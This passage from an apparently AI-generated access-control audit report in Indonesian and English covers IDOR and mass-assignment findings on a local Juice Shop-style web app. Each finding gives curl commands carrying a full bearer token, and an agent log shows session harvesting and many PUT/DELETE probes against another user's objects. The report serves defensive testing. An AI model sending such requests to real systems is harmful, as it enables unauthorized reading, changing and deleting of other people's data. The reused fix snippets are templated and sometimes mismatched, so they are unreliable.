  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 29: Insecure Direct Object Reference (Horizontal IDOR) on DELETE /api/Feedbacks/4
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Feedbacks/4` (`DELETE`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Feedbacks/4
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X DELETE "http://localhost:3000/api/Feedbacks/4" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"UserId\": 3, \"comment\": \"Keep up the good work! (anonymous)\", \"rating\": 3}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 30: Insecure Direct Object Reference (Horizontal IDOR) on GET /rest/basket/1
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/basket/1` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/rest/basket/1
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/rest/basket/1" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 31: Insecure Direct Object Reference (Horizontal IDOR) on GET /rest/user/authentication-details
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/user/authentication-details` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('admin')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/rest/user/authentication-details
7. HASIL: Data privat milik 'admin' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/rest/user/authentication-details" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 32: Parameter Tampering / Mass-Assignment on POST /api/Complaints
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/api/Complaints` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/api/Complaints' dengan menambahkan/mengubah parameter terlindungi 'UserId' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 201) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/api/Complaints" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"message\": \"QA access-control probe\", \"UserId\": 2}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
---

## 📝 Agent Synthesis & Executive Summary


---

## 🔍 Audit Trail & Model Reasoning Steps
### Step 1 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `discover_target_endpoints` with args `{"verify_live": true}`
* **Invoked Tool**: `harvest_user_sessions` with args `{}`
### Step 2 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Users/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/basket/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/BasketItems/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/rest/basket/{id}/checkout", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Cards/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 3, "param_name": "id", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"path_template": "/api/Feedbacks/{id}", "acting_user": "user_a", "target_owner": "user_b", "object_id": 2, "param_name": "id", "method": "GET"}`
### Step 3 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "BasketId", "path_template": "/api/BasketItems", "payload": {"ProductId": 1, "BasketId": 3, "quantity": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "id", "path_template": "/api/Users", "payload": {"email": "qa-probe-bola@juice-sh.op", "password": "QaProbe123!", "role": "customer"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/products/reviews", "payload": {"message": "qa probe review", "author": "bender@juice-sh.op", "productId": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/track-order", "payload": {"orderId": "5267-1234-5678-9012"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "BasketId", "path_template": "/api/BasketItems", "payload": {"id": 1, "BasketId": 3, "quantity": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "id", "path_template": "/api/Users", "payload": {"id": 3, "email": "bender@juice-sh.op"}, "target_owner": "user_b"}`
### Step 4 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}/coupon/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/BasketItems", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/api/Users", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_vertical_access` with args `{"endpoint_path": "/rest/order-history", "low_priv_user": "user_a", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/deluxe-membership", "method": "GET"}`
* **Invoked Tool**: `test_unauthenticated_access` with args `{"endpoint_path": "/rest/2fa/verify", "method": "GET"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 3, "param_name": "id", "path_template": "/rest/order-history/{id}/delivery-status", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 1, "param_name": "id", "path_template": "/rest/products/{id}/reviews", "target_owner": "user_b"}`
### Step 5 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "id", "path_template": "/rest/products/reviews", "payload": {"id": "gbrBZfGxzjXTffprN", "message": "qa probe", "author": "uvogin@juice-sh.op"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "orderId", "path_template": "/rest/track-order", "payload": {"orderId": "5267-1234-5678-9012"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Cards", "method": "POST", "param_name": "UserId", "tampered_value": 3, "payload": {"fullName": "QA Probe", "cardNum": 4000123456789010, "expMonth": 12, "expYear": 2099}}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Feedbacks", "method": "POST", "param_name": "UserId", "tampered_value": 3, "payload": {"comment": "qa probe feedback", "rating": 5}}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Cards", "method": "PATCH", "param_name": "UserId", "tampered_value": 3, "payload": {"id": 1}}`
* **Invoked Tool**: `test_parameter_tampering` with args `{"acting_user": "user_a", "endpoint_path": "/api/Feedbacks", "method": "PATCH", "param_name": "UserId", "tampered_value": 3, "payload": {"id": 1}}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/BasketItems/{id}", "payload": {"quantity": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Users/{id}", "payload": {"email": "bender@juice-sh.op", "username": ""}, "target_owner": "user_b"}`
### Step 6 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/BasketItems/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Cards/{id}", "payload": {"fullName": "QA Probe", "expMonth": 11}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Cards/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Feedbacks/{id}", "payload": {"comment": "qa probe", "rating": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Feedbacks/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}", "payload": {"quantity": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}/checkout", "payload": {"coupon": "QAPROBE"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 1, "param_name": "id", "path_template": "/rest/track-order/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "GET", "object_id": 3, "param_name": "id", "path_template": "/api/Addresss/{id}", "target_owner": "user_b"}`
### Step 7 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Users/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}/checkout", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}/coupon/{id}", "payload": {"coupon": "QAPROBE"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/rest/basket/{id}/coupon/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/rest/order-history/{id}/delivery-status", "payload": {"deliveryStatus": "delivered"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/rest/order-history/{id}/delivery-status", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/rest/products/{id}/reviews", "payload": {"message": "qa probe", "rating": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/rest/products/{id}/reviews", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 2, "param_name": "id", "path_template": "/rest/track-order/{id}", "payload": {"orderId": "2"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 2, "param_name": "id", "path_template": "/rest/track-order/{id}", "target_owner": "user_b"}`
### Step 8 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Addresss/{id}", "payload": {"streetAddress": "QA Probe St", "city": "QA City"}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Addresss/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Deliverys/{id}", "payload": {"name": "QA Probe Delivery", "price": 0}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Deliverys/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Hints/{id}", "payload": {"text": "qa probe", "order": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Hints/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Products/{id}", "payload": {"name": "QA Probe Product", "price": 0.01}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Products/{id}", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PUT", "object_id": 3, "param_name": "id", "path_template": "/api/Quantitys/{id}", "payload": {"quantity": 1}, "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "DELETE", "object_id": 3, "param_name": "id", "path_template": "/api/Quantitys/{id}", "target_owner": "user_b"}`
### Step 9 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "OrderId", "path_template": "/rest/order-history", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "OrderId", "path_template": "/rest/order-history/orders", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/authentication-details", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/change-password", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/data-export", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/erasure-request", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/security-question", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/whoami", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "POST", "object_id": 3, "param_name": "UserId", "path_template": "/v1/userinfo", "target_owner": "user_b"}`
### Step 10 [TOOL_CALL]
* **Engine LLM**: `god-auto` (`9router`)
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "OrderId", "path_template": "/rest/order-history", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "OrderId", "path_template": "/rest/order-history/orders", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/authentication-details", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/change-password", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/data-export", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/erasure-request", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/security-question", "target_owner": "user_b"}`
* **Invoked Tool**: `test_horizontal_idor` with args `{"acting_user": "user_a", "method": "PATCH", "object_id": 3, "param_name": "UserId", "path_template": "/rest/user/whoami", "target_owner": "user_b"}`
